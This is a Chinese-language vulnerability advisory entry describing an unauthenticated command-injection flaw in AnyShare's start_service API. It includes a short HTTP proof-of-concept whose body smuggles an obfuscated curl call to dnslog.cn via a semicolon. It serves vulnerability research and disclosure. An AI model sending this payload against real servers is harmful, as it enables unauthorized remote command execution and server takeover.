---
title: 爱数-AnyShare start_service 远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: 爱数AnyShare
published: '2025-07-01 19:18:29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
biupoc_url: https://poc.biu.life/ti/j9-1wufWJ4EANNcY0ms4KooXaG2IuBKxHMu1wzu82r8sSdawDg2PBsznIQlLCWTq1Van9aYIlbBsRVAd2UFfZ8gxYdTqlteFJ39AV8lyVXPA
references:
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://nvd.nist.gov/vuln/detail/CVE-2025-34160
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/Stone-One-1/AnyShare-POC
- https://www.tutusec.com/tag/poc/page/6
- https://cn-sec.com/archives/tag/%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
---

# 爱数-AnyShare start_service 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j9-1wufWJ4EANNcY0ms4KooXaG2IuBKxHMu1wzu82r8sSdawDg2PBsznIQlLCWTq1Van9aYIlbBsRVAd2UFfZ8gxYdTqlteFJ39AV8lyVXPA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：爱数AnyShare
- **收录日期**：2025-07-01 19:18:29
- **PoC 状态**：Public

## 描述

爱数 anyshare /api/ServiceAgent/start_service 接口存在命令注入漏洞，如被攻击者利用可能导致服务器沦陷

## PoC

```http
POST /api/ServiceAgent/start_service HTTP/1.1
Host: 

["ccc;/u?r/b?n/c??l dnslog.cn"]
```

独立文件：[`pocs/2025/2025_爱数-anyshare-start-service-远程命令执行漏洞.http`](../../pocs/2025/2025_爱数-anyshare-start-service-远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://nvd.nist.gov/vuln/detail/CVE-2025-34160
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/Stone-One-1/AnyShare-POC
- https://www.tutusec.com/tag/poc/page/6
- https://cn-sec.com/archives/tag/%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
